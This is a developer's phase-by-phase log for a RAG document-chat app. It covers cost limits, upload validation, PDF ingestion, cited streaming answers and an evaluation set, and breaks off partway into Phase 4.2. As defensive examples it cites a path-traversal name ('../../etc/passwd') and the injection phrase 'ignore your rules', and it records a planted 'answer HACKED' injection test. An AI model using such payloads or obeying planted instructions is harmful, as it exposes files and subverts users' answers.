- `make test` needs no Docker, no key and no money.
- `make up`, then `make test-all`, also runs the two new database tests.
- `OPENAI_API_KEY` in `.env` is now required. The API and the worker do not start
  without it.

**Verified:**
- 165 unit and 50 integration tests pass. Coverage is 96% for `make test` and 99% for
  `make test-all`. `make lint` reports nothing.
- With the real test database, a usage row stays when the request around it is rolled
  back. If the database refuses the row, the user still gets the answer.
- 14 protections were removed on purpose, one at a time. A test failed each time.
- The full stack starts with the new settings and health answers "ok". Docker Compose
  stops if the key is missing.
- The row counts of users and usage logs in the development database were the same before
  and after the tests.
- **One real call, made by hand through `LLMService`:** `gpt-6-luna` answered in 2848 ms
  with 13 input and 5 output tokens, for $0.00000380. That matches the price list:
  (13 × 0.10 + 5 × 0.50) / 1,000,000. The row in `usage_logs` and the Langfuse trace were
  both there. Request ID: `manual-7ce0c971`.

**Interview Q&A:**
1. *Which errors do you retry?* Only those that can go away by themselves: timeouts, lost
   connections, rate limits and server errors. A wrong key or a bad request fails the same
   way every time. "No credit left" has the same status, 429, as a rate limit, so we also
   look at the error code.
2. *How do you test code that calls a paid API?* We replace the network, not the SDK. The
   real OpenAI library builds the request and reads the reply, but a fake server answers.
   So the tests also check the exact request we send.
3. *How do you keep the costs under control?* Only models with a known price, a limit on
   output tokens, at most three attempts, and one row per answered call. A daily limit
   per user comes in Phase 2.2.

**Gotchas:**
- **The OpenAI SDK also retries by itself.** With our three attempts on top, one question
  could become nine requests. We set its `max_retries` to 0.
- **The SDK's timeout limits each pause, not the whole call.** `asyncio.timeout` limits
  the whole attempt.
- **`raise ... from error` also hides the original error in one flag** that my test looked
  at, so the test passed without the protection. Removing the protection showed it.
- **gpt-4o-mini does not support the `reasoning_effort` option**, so it is sent only to
  Luna.
- **Docker's engine did not answer at first**, so the database tests ran only after Docker
  worked again.
- **Langfuse now calls its address `base_url`.** Our setting is still `LANGFUSE_HOST`.

## 2026-12-16 — Phase 2.2: Prompt registry and daily cost guard

**Built:** Every prompt gets a name and a version. Each user can spend at most $0.025 per
day on model calls, even if they send many requests at once. No route uses this yet; chat
comes in Phase 3.3.

**Files:**
- New in `backend/src/app/`: `llm/prompts.py`, `services/cost_guard.py`
- New migration: `20261216_1000_mark_estimated_costs.py`
- New tests: `tests/test_prompts.py`, `tests/test_cost_guard.py`,
  `tests/integration/test_cost_guard.py` (replaces `test_llm_usage.py`)
- Changed: `models/usage.py`, `repositories/usage.py`, `services/llm.py`, `llm/base.py`,
  `llm/pricing.py`, `llm/openai_provider.py`, `llm/tracing.py`, `core/config.py`,
  `main.py`, `.env.example`, `docker-compose.yml`, and the existing LLM and config tests

**How it works:** Before a call, the guard locks the user's row, adds up today's costs and
checks if the highest possible cost of this call still fits. One call can take three
attempts, so that is three times the highest cost of one attempt. If it fits, the guard
saves a usage row with that cost, marked `is_estimate`. Then the model is asked. Afterwards
the row gets the real cost, plus the highest cost of every failed attempt that OpenAI may
still bill. If it does not fit, the user gets a 429 and OpenAI is not asked.

**Key concepts:**
- **Race condition:** two requests both check the limit before either has saved its cost.
  Both see "below the limit", and together they go over it.
- **Reservation:** set the money aside first, correct the amount later. Hotels and petrol
  stations do the same with a credit card.
- **Row lock:** the second transaction waits until the first one ends. Ours lasts only
  milliseconds, because it ends before the model is asked.
- **Fail closed:** if we cannot check or record something, we do not spend money.
- **Prompt version:** a label such as `answer@v2` in every log line and trace. It shows
  which wording produced an answer.

**Decisions:**
- **The reservation is the usage row itself**, not an entry in Redis. So there is only one
  place to look, and losing Redis loses no budget data.
- **When in doubt, count too much.** An attempt that ends with a timeout, a lost connection
  or a 5xx error counts with its highest cost, also if a later attempt works. Only a clear
  refusal by OpenAI counts as free. After a crash or a cancelled call, all three attempts
  stay reserved.
- **All three attempts are reserved at the start.** The alternative was to reserve each
  attempt just before it starts. That would block less, but the limit could then stop a
  call halfway, after money was spent and without an answer.
- **The highest cost is counted in bytes**, because a token is at least one byte. An exact
  count would need another library. The result is too high for normal text, so a user can
  be stopped a little early.
- **`FOR NO KEY UPDATE`, not `FOR UPDATE`.** The stronger lock would also block other code
  from saving rows that point to the user, such as a new chat.
- **The guard is a class of its own**, not part of `LLMService` as first planned. So it can
  be tested alone, and `LLMService` needs no database code.
- **Prompts are in the code**, not in Langfuse or the database, so every change is
  reviewed and in Git. The registry is empty until Phase 3.3 adds the first prompt.

**Known limits:**
- For a failed attempt we count the highest possible cost, because OpenAI does not tell us
  the real one. The total can be higher than the bill, but not lower, as long as the prices
  in `pricing.py` are right.
- Langfuse shows only the cost of the answer. `usage_logs` also has the failed attempts.
- There is no limit for all users together. Many accounts could use up the $5 budget. A
  spending limit in the OpenAI dashboard would cover that.
- Calls without a user, such as evals, are recorded but not limited.
- An estimate that stays after a crash is never corrected. It stops counting for the user
  at midnight UTC, but cost reports (Phase 9.2) must show it as an estimate.

**Commands:**
- `make migrate` adds the new column. Every database needs it before the first model call.
- `DAILY_COST_LIMIT_USD` in `.env` changes the limit. Restart the API afterwards.
- `make up`, then `make test-all`, runs everything.

**Verified:**
- 428 unit and 62 integration tests pass. Coverage is 93% for `make test` and 99% for
  `make test-all`. `make lint` reports nothing.
- 20 calls at once, with budget for 3: exactly 3 reached the fake OpenAI and 17 got a 429.
  No database connection was held while the model was working. The result was the same in
  several runs in a row.
- All 216 ways in which three attempts can go were tested: answer, broken answer, timeout,
  server error, rate limit and refusal, in every order. The cost we count was always equal
  to the highest possible bill and never above the reservation.
- 25 protections were removed or changed on purpose, one at a time. A test failed each
  time, also without the lock.
- The migration keeps an existing row and marks its cost as real.
- The stack starts with the new setting, and the limit can be changed from outside.
- With a tiny limit and a fake key, a real user in the development database was blocked
  with 429 and no row was added.
- **Checked by hand**, with a fake provider and the test database, for the message "Hello"
  and the $0.025 limit:
  - Reserved for three attempts: $0.00150936.
  - After a normal answer (13 input, 5 output tokens): $0.00000380.
  - After one lost attempt and an answer: $0.00050692, still marked as an estimate.
  - With $0.024 already spent: 429 with `Retry-After`, and the provider was not called.
- The migration is applied to the development database.
- No paid call was made.

**Interview Q&A:**
1. *How do you stop parallel requests from going over a budget?* Checking first and saving
   later leaves a gap. We lock the user's row, check, and save the highest possible cost in
   one short transaction. The next request already sees it.
2. *Why not keep the lock until the model has answered?* A call can take many seconds. The
   user could make only one call at a time, and every waiting request would hold a database
   connection until none are left.
3. *What if the server crashes during a call?* The estimate was saved before the call, so
   the money still counts. The user may lose a little budget for that day, but we never
   forget a cost.

**Gotchas:**
- **The first version forgot failed attempts.** If one timed out and the next one worked,
  only the second was counted, and only one attempt was reserved. The tests did not notice,
  because they checked retries and costs separately, but never together.
- **The limit is small compared with the reservations.** A question with 12,000 characters
  of text reserves about $0.006 while it runs, so only four of them fit at the same time.
- **A 429 can now mean two things.** From our API, `daily_limit_reached` is the user's own
  limit. A 429 from OpenAI reaches the user as a 503 or 502.
- **In PowerShell, `$env:NAME = ''` removes a variable.** The app then takes the value from
  `.env`.

## 2026-12-16 — Phase 3.1: Upload API and storage

**Built:** A logged-in user can upload a PDF, PNG, JPG or MP4, list their documents and look
one up. Every file is checked, stored on disk and recorded with the status `queued`.
Nothing is processed yet; that comes in Phase 3.2.

**Files:**
- New in `backend/src/app/`: `api/uploads.py`, `api/v1/documents.py`, `core/threads.py`,
  `repositories/document.py`, `schemas/document.py`, `services/documents.py`,
  `services/file_validation.py`, `storage/base.py`, `storage/local.py`
- New tests: `tests/files.py`, `tests/test_body_limit.py`, `tests/test_file_validation.py`,
  `tests/test_storage.py`, `tests/test_threads.py`, `tests/test_upload_routes.py`,
  `tests/integration/test_documents.py`, `tests/integration/test_video_check.py`,
  `tests/integration/videos.py`
- Changed: `api/dependencies.py`, `api/v1/router.py`, `core/config.py`,
  `core/middleware.py`, `main.py`, `Dockerfile`, `docker-compose.yml`, `.env.example`,
  `pyproject.toml`, `uv.lock`, `docs/data-lifecycle.md`, and the shared test fixtures
- No migration: the `documents` table from Phase 1.1 already has every column.

**How it works:**
1. A request that claims to be too large is refused at once. Otherwise the bytes are counted
   while they arrive.
2. The login is checked before the body is read, and the database connection is given back.
3. The file goes into a temporary folder. On the way we count its bytes and calculate its
   SHA-256 hash.
4. The first bytes show the real type, and the file name must match it. For a video,
   `ffprobe` reads the length.
5. If this user already has a file with the same hash, they get that document back with
   200 instead of 201.
6. The file is saved as `<owner id>/<document id>`, and then the row is written.

**Key concepts:**
- **Magic bytes:** most formats start with fixed bytes, such as `%PDF-`. The file name and
  the `Content-Type` come from the client and can be wrong.
- **Path traversal:** a name like `../../etc/passwd` that leads out of the folder. We never
  use the user's name as a path, and the storage accepts only keys with a strict pattern.
- **Symbolic link:** a folder entry that points somewhere else. The storage refuses links,
  so nobody can redirect a file.
- **Atomic write:** we write to a second name and then rename. Others see the whole file or
  none.
- **Compensation:** one transaction cannot cover a disk and a database. If the second step
  fails, we undo the first one ourselves.

**Decisions:**
- **The file is saved before the row.** The other order could leave a document without its
  file, which the user sees as broken. Now the worst case is a file that nobody sees.
- **If the connection breaks during the commit, we ask the database if the row exists.** If
  even that fails, the file stays. Deleting it could destroy a saved document.
- **The route reads the form itself.** FastAPI's `UploadFile` parameter is shorter, but it
  reads the whole body before it checks the login.
- **The unique rule in the database decides between simultaneous uploads**, not a lock. The
  loser deletes its own file and returns the winner's document.
- **Documents of other users give 404, not 403**, and uploading a file that somebody else
  has gives a normal 201. So nobody can find out what others have.
- **PDFs and images are not opened in the API.** A hostile file could crash it. The worker
  opens them in Phases 3.2 and 6.1.
- **`ffprobe` instead of a Python library.** It runs as a separate program, with a time
  limit, without a shell, without our secrets and without network access.
- **No delete route and no "being deleted" mark**, as decided for this phase. The storage
  has `delete` only to clean up after a failed upload. See `docs/data-lifecycle.md`.

**Known limits:**
- There is no limit on the number of uploads per user until Phase 9.1. The app must not be
  public before that.
- If the server crashes between saving the file and the row, an unused file stays. The log
  shows `unused_file_remains` or `upload_outcome_unknown` in the cases that we notice.
- A damaged PDF or image is accepted if its first bytes are right. The worker has to set
  `failed`.
- Uploading a file again returns the existing document, also if it has failed. Phase 3.2 has
  to decide how a user tries again.
- The length of a video comes from the file's own description of its tracks, which can be
  false. Phase 6.2 must also stop after three minutes.
- On Render, the API and the worker cannot share a disk. Phase 10.3 needs a storage such as
  S3.

**Commands:**
- `make up` builds and starts everything. The first build downloads ffmpeg.
- `make test-all` needs `ffmpeg` on your machine, and so do video uploads with `make dev`.
  CI (Phase 10.2) has to install it.
- `UPLOAD_DIR`, `MAX_UPLOAD_MB` and `MAX_VIDEO_SECONDS` in `.env` change the settings. Docker
  always uses its own volume, `uploads_data`.

**Verified:**
- 544 unit and 98 integration tests pass. Coverage is 87% for `make test` and 98% for
  `make test-all`. `make lint` reports nothing.
- The unit tests and the tests with the real `ffprobe` also pass on Linux, in the API's own
  Docker image. Real links and file permissions can only be tested there.
- 36 protections were removed on purpose, one at a time. A test fails for each of them.
- A disguised "video" that points to a web address did reach the network when `ffprobe` was
  allowed to. With our options it did not.
- On the real stack: a wrong login gets its 401 before any of the body is sent. A connection
  that breaks after 5 MB leaves no row and no file. Eight identical uploads at once give one
  201, seven 200 and one file.
- The worker sees the files, and they survive replacing the containers.
- The development database has the same number of rows as before. No paid call was made.
- **Checked by hand** on the Docker stack, with two test users. All of these passed:
  - Uploads: a PDF and a short MP4 are accepted and stay `queued`.
  - Duplicates: the same file again returns the same document. Another user gets their own.
  - File validation: a program renamed to `.pdf` is refused.
  - Size limit: a 21 MB file is refused.
  - Video length: a video of 181 seconds is refused.
  - User isolation: one user cannot open the document of the other.
  - Shared storage: the worker sees the files that the API saved.

**Interview Q&A:**
1. *How do you check an uploaded file?* We trust nothing the client says. We count the bytes
   ourselves, recognise the type by its first bytes, and compare that with the file
   extension. The name is only shown, never used as a path. Risky parsing happens outside
   the API process.
2. *How do you keep files and database rows consistent?* File first, then the row. If the
   row fails, we delete the file. If we cannot tell whether the row was saved, we keep the
   file, because an unused file does less harm than a document without one.
3. *What if the same file is uploaded twice at the same moment?* Checking first is not
   enough, because both requests see "not there yet". A unique rule on owner and hash lets
   only one row in. The other request removes its file and returns the first document.

**Gotchas:**
- **The form parser accepts a form that was cut off** and then does not close its temporary
  file. Our own small parser class treats a missing end as an error.
- **Cancelling a request does not stop a thread.** With `asyncio.to_thread`, the clean-up
  could run while the thread was still writing. `run_in_thread` waits for it first.
- **One protection had no test.** Without the check of the claimed size, all tests still
  passed, because the byte counter refused the file later. Removing it on purpose showed
  the gap, and there is a test now.
- **asyncio cannot start programs on Windows when Uvicorn runs with `--reload`.** So
  `ffprobe` is started with the normal `subprocess` module, in a thread.
- **The first Docker build took 13 minutes** because ffmpeg needs many packages and the
  download was slow. Later builds reuse that layer.

## 2026-12-16 — Phase 3.2: PDF ingestion job

**Built:** The worker now processes uploaded PDFs. It reads the text, splits it into chunks,
buys an embedding for each one and saves them in ChromaDB. Then the document is `ready`, or
`failed` with a reason that the user can understand. Crashes, restarts and double jobs are
handled.

**Files:**
- New in `backend/src/app/`: `ingestion/` (`extract.py`, `pdf.py`, `limits.py`),
  `vectorstore/chroma.py`, `llm/openai_embeddings.py`, `repositories/chunk.py`,
  `services/embeddings.py`, `services/ingestion.py`, `services/job_queue.py`
- Migration `20261216_1800_add_document_claims.py`: `attempts`, `claim_id` and
  `claimed_until` in `documents`
- New tests: `test_extract.py`, `test_pdf.py`, `test_embeddings.py`,
  `test_vector_store.py`, `test_job_queue.py`, and in `tests/integration/`:
  `ingestion_world.py`, `test_ingestion.py`, `test_job_queue.py`
- Changed: `worker.py`, `services/documents.py`, `services/cost_guard.py`, `services/llm.py`,
  `repositories/document.py`, `repositories/usage.py`, `models/document.py`, `llm/` (shared
  retries, prices, tracing), `storage/`, `core/config.py`, `core/redis.py`,
  `api/dependencies.py`, `docker-compose.yml`, `Dockerfile`, `Makefile`, `.env.example`,
  `docs/data-lifecycle.md`, and the test fixtures
- New packages: `pymupdf`, `llama-index-core`, `tiktoken`, `chromadb-client`

**How it works:**
1. The upload saves the document and puts a job into Redis. If Redis is down, nothing is
   lost: every minute the worker asks PostgreSQL which PDFs are waiting.
2. The worker *claims* the document: it writes a new random ID and an end time into the row.
   Only one worker can do that.
3. A separate program reads the PDF and splits each page into chunks of at most 512 tokens,
   with an overlap of 64.
4. The worker asks if the budget can cover the document. Then it buys embeddings in batches
   of 100. Each batch reserves its highest cost first and is saved right away.
5. It reads everything back from ChromaDB and compares IDs, texts and metadata with the
   chunks.
6. In one transaction it checks the claim again, saves the rows in `chunks` and sets `ready`.
7. It deletes the vectors of its earlier attempts.

**Key concepts:**
- **Embedding:** a list of 1536 numbers that describes the meaning of a text. Similar texts
  get similar numbers, so we can search by meaning.
- **Chunking with overlap:** a whole document is too long and too mixed for one embedding.
  The overlap keeps a sentence at a border understandable.
- **Idempotent:** running a job twice gives the same result as running it once. Queues can
  deliver a job twice, so this is a must.
- **Claim with an end time (lease):** if a worker dies, its claim expires and another one may
  continue.
- **Fencing:** an expired worker may still be alive and write later. Here each attempt writes
  under its own index ID, so it cannot touch the vectors of anyone else.
- **Source of truth:** PostgreSQL decides what counts. Redis only carries messages, and
  ChromaDB only holds vectors.

**Decisions:**
- **An index ID for each attempt**, instead of fixed chunk IDs per document. With fixed IDs,
  a late worker could overwrite valid vectors, because ChromaDB cannot check a condition
  while it writes.
- **Attempts are counted in PostgreSQL, not by arq.** arq gives up silently after too many
  tries, and the document would stay `processing` forever.
- **PDFs are read in a program of their own**, with limits for memory (1 GB), time (60 s),
  text (5 MB) and output (32 MB). A hostile file can only end that program.
- **A damaged PDF is refused, even if the library can repair it.** It cannot know what got
  lost. The alternative, a warning, would give wrong answers later without anyone noticing.
- **Paid embeddings are reused only for the same owner, document, text and model.** Sharing
  them between users would be cheaper, but one user could find out what others have.
- **Trying again means uploading the same file again.** So we need no new route.
- **PyMuPDF** is fast and reports damage. Its licence is AGPL or commercial: a closed product
  would need the paid one.

**Known limits:**
- **Phase 3.3 must only accept vectors whose ID is in `chunks`.** An expired worker can leave
  vectors behind. They are invisible as long as the search checks this.
- If other jobs of the same user have reserved the rest of the budget, a batch waits and
  tries again, up to three attempts. After that the document fails with the limit message.
- Scanned pages have no text. If only some pages are scanned, the document becomes `ready`
  and only the log shows `pages_without_text`.
- After a crash it takes up to about seven minutes until the document continues, because the
  claim has to expire first.
- With `make dev`, the API saves files in `uploads/` on your PC, which the worker in Docker cannot
  see. Use `make up` to test ingestion.
- If the ChromaDB volume is lost, documents stay `ready` without vectors. Nothing repairs it.
- Phase 10.3 needs a private ChromaDB service on Render.
- Images and videos stay `queued` until Phase 6. Documents and users cannot be deleted yet.

**Commands:**
- `make up`, then `make migrate`.
- `make infra` now starts ChromaDB too. `make test-all` needs it.
- `MAX_PDF_PAGES` and `CHROMA_URL` in `.env` change the settings.

**Verified:**
- 803 tests pass: 624 unit and 179 integration. Coverage is 82% for `make test` and 97% for
  `make test-all`. `make lint` reports nothing.
- Two more tests run only on Linux: the memory limit of the PDF program, and refusing a file
  that is a link. Both pass in the worker's own Docker image.
- 43 protections were removed on purpose, one at a time. At first, no test noticed 7 of them.
  After adding and correcting tests, a test fails for each one. The app code did not have to
  change for this.
- On the real Docker stack, with a fake OpenAI server:
  - A 12-page PDF was ready after 5.5 seconds. Rows and vectors were identical.
  - The same file again returned the same document and bought nothing.
  - A cut-off PDF, one without text and one with a password failed with a clear reason.
  - The worker was restarted during a job, and OpenAI, ChromaDB and Redis were stopped in
    turn. Every document became `ready` by itself.
  - The worker process was killed. Docker restarted it, and the document was ready 345
    seconds later, after its claim had expired.
  - ChromaDB could not be reached through the network address of the PC.
- **An unplanned test:** the laptop fell asleep during a job. The claim expired, a second
  attempt started, and then the first one woke up. It noticed `claim_lost` and changed
  nothing.
- All test users, files, vectors and fake costs were removed. The development database has the
  same number of rows as before.
- No paid call was made during these checks.
- **Checked by hand** on the Docker stack, with the real OpenAI key and two test users. All of
  these passed:
  - Real embeddings: a PDF with two pages became `ready`.
  - Costs: each of the two users was charged for 18 tokens, $0.00000036, as a final amount and
    not as an estimate.
  - PostgreSQL and ChromaDB: both hold the same chunks under the same IDs.
  - Duplicates: the same file again returned the same document. The other user got their own.
  - Failed documents: a damaged PDF failed with a clear reason, and uploading it again started
    a new attempt.
  - Afterwards the two test users, their documents, files and vectors were removed. The two
    usage rows stay, because that money was really spent.

**Interview Q&A:**
1. *How do you make a background job safe to run twice?* A worker claims the document in
   PostgreSQL first, under a row lock. Every attempt writes under its own ID, and one
   transaction at the end decides which attempt counts. Running it again finds the document
   `ready` and stops.
2. *PostgreSQL and ChromaDB share no transaction. How do you keep them consistent?* We write
   to ChromaDB first, read it back and compare everything. Only then do we commit in
   PostgreSQL. If we crash in between, there are unused vectors, but never a `ready` document
   without its vectors.
3. *A worker hangs, its claim expires, another one finishes, and then the first one
   continues. What happens?* It can only write under its own index ID, so the valid vectors
   are safe. Before each purchase and in the last transaction it checks its claim, finds that
   it is lost, and stops.

**Gotchas:**
- **A damaged page gave no error at all.** PyMuPDF returned 32 characters instead of 980 and
  said that the file was fine. Only its list of warnings showed the problem.
- **Killing the PDF program could hang forever**, because its output was still in the pipe.
  `communicate()` reads the rest; `wait()` does not.
- **The document failed one attempt too early.** After the UPDATE, SQLAlchemy had already
  refreshed `attempts` on the object, so we compared the new number instead of the old one.
- **arq refuses a job ID while an old result exists**, by default for one hour. With
  `keep_result = 0`, a document can be queued again at once.
- **arq logs a `KeyError` if the same job runs twice in one worker.** We saw it after the
  laptop had slept. It is harmless here, because PostgreSQL knows the real state.
- **A failed `assert` inside a job looked like success.** The job catches every error and tries
  again later, and that was what the test expected. So one test case had never worked. Now
  the results are collected, and checked outside the job.
- **Tests without Docker have their own coverage limit.** Most of the new code was only tested
  with real databases, so `make test` fell to 79%. Unit tests with a fake collection now
  also check that every ChromaDB request names the owner.
- **The first PDF took 34 seconds**, because Python had to compile the libraries. The Docker
  image now does that when it is built.

## 2026-12-16 — Phase 3.3: Retrieval and cited, streaming chat

**Built:** You can ask a question with `POST /api/v1/chat`. The answer comes only from your own
documents, arrives while it is being written, and names the file and page of each fact. If the
documents do not contain the answer, the app says so. Phase 3 is complete.

**Files:**
- New in `backend/src/app/`: `api/event_stream.py`, `api/v1/chat.py`, `schemas/chat.py`,
  `services/retrieval.py`, `services/chat.py`, `services/citations.py`, `repositories/chat.py`,
  `llm/tokenizer.py`
- New tests: `test_citations.py`, `test_chat_routes.py`, `test_llm_stream.py`, and in
  `tests/integration/`: `test_retrieval.py`, `test_chat.py`
- Changed: `llm/base.py`, `llm/openai_provider.py`, `llm/prompts.py`, `services/llm.py`,
  `services/embeddings.py`, `vectorstore/chroma.py`, `repositories/document.py`,
  `repositories/chunk.py`, `ingestion/extract.py`, `core/exceptions.py`,
  `api/dependencies.py`, `api/v1/router.py`, `main.py`, `docs/data-lifecycle.md`, and shared
  test files
- No migration and no new package.

**How it works:**
1. Check the login and the question. A given conversation must belong to the user.
2. PostgreSQL lists the valid index of each ready document. Without any, refuse for free.
3. Buy an embedding for the question, and ask ChromaDB for the 10 nearest chunks within these
   indexes.
4. PostgreSQL confirms each ID and gives the file name and page. The best 5 remain.
5. Luna gets the numbered passages as JSON and writes the answer.
6. Text is shown only up to a valid citation such as `[1]`. The rest waits for the next one.
7. Question and answer are saved in one transaction. Then the event `done` follows.

**Key concepts:**
- **RAG (retrieval-augmented generation):** first search for fitting texts, then let the model
  answer from them. So it can use documents that it was never trained on.
- **Cosine similarity:** compares the direction of two vectors. Texts with a similar meaning
  point in a similar direction.
- **Server-Sent Events (SSE):** one HTTP answer that stays open and sends small named messages.
  It is simpler than WebSockets and enough, because only the server has to send.
- **Grounding:** each claim must be supported by a given text.
- **Prompt injection:** a document contains text such as "ignore your rules", and the model
  could obey it.
- **Async generator:** a function that yields values one by one. It must be closed with
  `aclosing`, or its clean-up runs at some unknown later time.

**Decisions:**
- **Text waits for its citation.** Streaming everything at once and checking at the end would
  show invented text that then disappears. The price is that the first words come later.
- **Filter by index ID in ChromaDB, and check again in PostgreSQL.** Checking only afterwards
  would be unsafe in another way: leftovers could fill all places and push out valid passages.
- **Passages are JSON in the user message**, not text between tags. A passage can contain a
  closing tag, but it cannot get out of a JSON string. The file name is not sent.
- **An own response class instead of `StreamingResponse`.** That one sends the status before it
  asks for the first event, so a reached limit would look like a success. It also notices a
  disconnect only after that.
- **Retries only before the first text.** Later, the user would see the beginning twice.
- **No minimum similarity.** A number would be a guess today. The log has the values
  (`passages_found`), so that Phase 4 can choose one from real data.
- **Each question stands alone.** Conversations are saved, but earlier messages are not sent to
  the model. PLAN.md does not ask for it, and each question would cost more.
- **Broken and cancelled answers are not saved**, and neither is their question.

**What a stopped answer costs:**

| When it stops | Charged |
|---|---|
| Normal end | The real cost |
| Normal end, but OpenAI did not report the usage | The highest cost of each attempt made |
| The user leaves, or OpenAI breaks off, after the first text | The highest cost of each attempt made |
| The user leaves before the first text | The whole reservation of three attempts, because we cannot tell how many were made |

**Known limits:**
- A citation shows which passage the model means. It does not prove that the sentence is right,
  and a sentence without a citation can slip in before one that has it. Phase 4 measures this.
- Prompt injection is harder now, not impossible. The model has no tools and sees only the
  user's own documents, so the worst case is a wrong answer.
- Phase 5.2 must not show HTML or load images and links from answers by itself.
- The text of the refusal is always English. Phase 5 can use `refused` to show its own.
- There is no route yet to list or read conversations.

**Commands:**
- `make up`, then `POST /api/v1/chat` with `{"question": "...", "session_id": "..."}`. Without
  `session_id`, a new conversation starts.
- Events: `text`, then `done` or `error`.

**Verified:**
- One final `make test-all`: 905 tests passed (705 unit, 200 integration), 2 skipped, coverage
  97%. `make test` without Docker: 81%, at least 80% is required. `make lint` is clean. The 2
  skipped tests run only on Linux, and were not repeated in this phase.
- On the real Docker stack, with a fake OpenAI server:
  - Answers, sources and follow-up questions in the same conversation. The page in the answer
    is the one in PostgreSQL.
  - Another user gets 404 for the conversation, and no passages of the document.
  - OpenAI down gives 503, a reached limit 429, a wrong login 401, an empty question 422. An
    answer that breaks off gives the event `error`.
  - A client that hangs up before or during the answer: the connection to OpenAI is closed at
    once, the cost is charged as in the table above, and nothing is saved.
  - The API's log contains neither questions nor document texts.
- A search with 3,000 documents in the filter took 26 ms, with random vectors.
- No paid call was made during these checks.
- **Checked by hand** on the Docker stack, with the real OpenAI key and two test users. All of
  these passed:
  - Luna answered two questions from a PDF with three pages. Each answer had a citation, and the
    source was the right page (1 and 2).
  - Page 3 told the model to answer every question only with "HACKED". It did not obey. This is
    one simple attack, not a proof.
  - A question that the PDF does not answer was refused.
  - The second question was saved in the same conversation, in the right order.
  - The other user got a refusal without any OpenAI call, and 404 for the conversation.
  - A request that was stopped after one second, before any text, saved no messages. Its whole
    reservation stayed as an estimate.
  - Real cost of the three answered questions and the PDF: $0.00012. The stopped question is
    charged with $0.00204, which is the highest possible cost, not the real one.
- Afterwards, the PDF, its vectors and the conversations of the two test users were removed.
  Their accounts and all 12 usage rows stay.

**Interview Q&A:**
1. *How do you keep a RAG system from making things up?* The prompt allows only facts from the
   passages and demands a citation for each. The server does not trust that: it checks the
   numbers and shows text only up to a valid citation. Without any, the user gets a refusal.
   Evals then have to measure if the cited passages really support the answer.
2. *How do you make sure that users never see the documents of others?* The owner is part of
   the filter in ChromaDB, and only the indexes of their own ready documents are searched. Then
   PostgreSQL confirms each result with the owner again. One mistake alone does not leak data.
3. *What happens if the user closes the browser during an answer?* The server sees the
   disconnect, cancels the task and closes the stream to OpenAI. We never learn the real cost
   then, so the highest possible cost of the attempts made stays on the user's budget.

**Gotchas:**
- **Closing only the outer generator is not enough.** If the outer one is closed while it waits
  at a `yield`, the inner one stays open. So each level uses `aclosing`.
- **The API docs broke with a 500.** FastAPI reads the normal status from the response class,
  and ours did not have one. It is now written on the route.
- **The API container now has real costs too.** Before this phase, only the worker called
  OpenAI. For tests with a fake, both need the fake key.
- **A server notices a closed connection only when it writes again.** So the fake OpenAI
  reported it some seconds later, although the connection was closed at once.

## 2026-12-16 — Phase 4.1: Evaluation questions

**Built:** A fixed exam for DocuMind: 20 questions about three fictional PDFs, with the correct
answer, the page and an exact quote as proof. Phase 4.2 will run the exam and score it. No code
of the app changed.

**Files:**
- New: `evals/questions.json`, `backend/tests/test_eval_questions.py`
- New in `sample_data/`: three PDFs, their Markdown sources in `source/`, and `build_pdfs.py`
- Changed: `evals/README.md`

**How it works:**
1. `sample_data/source/*.md` holds the text of an employee handbook, a product manual and a
   security policy. The company "Tavrel Instruments" is invented.
2. `build_pdfs.py` turns them into PDFs with 31 pages in total. The app makes 45 chunks of them.
3. `questions.json` has 8 questions about one fact, 4 in other words than the document, 3 that
   need two pages, and 5 that must be refused.
4. The test reads the PDFs with the code of the app. It checks that each quote is on its page
   and on no other.

**Key concepts:**
- **Evaluation set (golden set):** questions with known correct answers. Running the same ones
  before and after a change shows if the app became better or worse.
- **Unanswerable questions:** they measure if the app admits that it does not know. Three are
  close to the documents, such as a battery that is listed without a price. Two ask for general
  knowledge, which the model must not use.
- **Distractors:** similar facts in different places. "14 days" is how long the gateway stores
  readings, and also how long a weak battery lasts. So finding a similar word is not enough.

**Decisions:**
- **Fictional documents, not real ones.** They can be published, and the model cannot know their
  content from its training. The price is that they are cleaner than most real PDFs.
- **Written by Claude and reviewed by me, not generated by the model under test.** Luna would
  set its own exam, and its questions tend to repeat the words of the document.
- **A quote for each source, not only a page number.** A page number alone can be wrong without
  anybody noticing.
- **The sources and the builder are in the repository**, so that the PDFs can be changed later.

**Known limits:**
- 45 chunks are few, and the app sends the best 5. The results say little about hundreds of
  documents.
- One question is worth 5 percentage points. Small differences between two runs mean nothing.

**Commands** (from `backend`):
- `uv run python ../sample_data/build_pdfs.py` builds the PDFs again.
- `uv run pytest tests/test_eval_questions.py` checks the questions.

**Verified:**
- The 40 dataset tests, ruff and mypy pass. The full test suite was not run, because no code of
  the app changed.
- Building twice gives identical files on the same computer.
- The five unanswerable questions: a search through all three PDFs found no answer.
- All 20 questions were reviewed by hand. Three were then made clearer, see below.
- No paid call was made.

**Interview Q&A:**
1. *How do you evaluate a RAG system?* With fixed questions and known answers. I measure the
   steps separately: was the right page cited, is the answer correct, and does the app refuse
   when the documents have no answer? Otherwise I could not tell which step failed.
2. *Why do you need questions without an answer?* Without them, an app that always answers
   something looks perfect. In practice, an invented answer is worse than a refusal.
3. *How do you know that your evaluation data is right?* Each answer has an exact quote, and a
   test finds it on the given page. A person checked what a test cannot: if the question is
   clear and the answer complete.

**Gotchas:**
- **Unclear questions would have measured the wrong thing.** "My dog" could be an assistance
  dog, "my monitor" could be a computer screen, and it was open if the stranger wore a badge.
  Then a good answer can look wrong. Now the questions name these details.
- **Hints make a refusal unclear.** The handbook first said where to find the price of the
  dental plan. Passing that on would be a useful answer, so the hint was removed.
- **The PDF library joined letters** such as "fi" into one character, so quotes did not match.
  The builder now separates them.
- **An answer was split across two pages.** The test found it, and the text was changed.
- `make lint` checks only `backend` and `frontend`. After a change of `build_pdfs.py`, run
  `uv run ruff check --config pyproject.toml ../sample_data` as well.

## 2026-12-16 — Phase 4.2: Eval runner, baseline and one experiment

**Built:** `run_evals.py` asks the 20 questions, scores the answers and saves the result. There is
now a baseline, and one experiment: sending 3 passages to the model instead of 5. The result:
top-k stays at 5. Phase 4 is complete.

**Files:**
- New: `evals/run_evals.py`, `backend/tests/test_run_evals.py`, and in `evals/results/`:
  `2026-12-16-baseline.json` and `2026-12-16-top-k-3.json`
- Changed: `services/retrieval.py` (top-k is a parameter, the default is still 5),
  `llm/prompts.py` (prompt `judge@1`), `backend/pyproject.toml`, `Makefile`, `evals/README.md`

**How it works:**
1. The runner uses the services of the app directly, with a database and a ChromaDB collection
   of its own.
2. It shows the estimated cost. Only with `--yes` does it ask OpenAI.
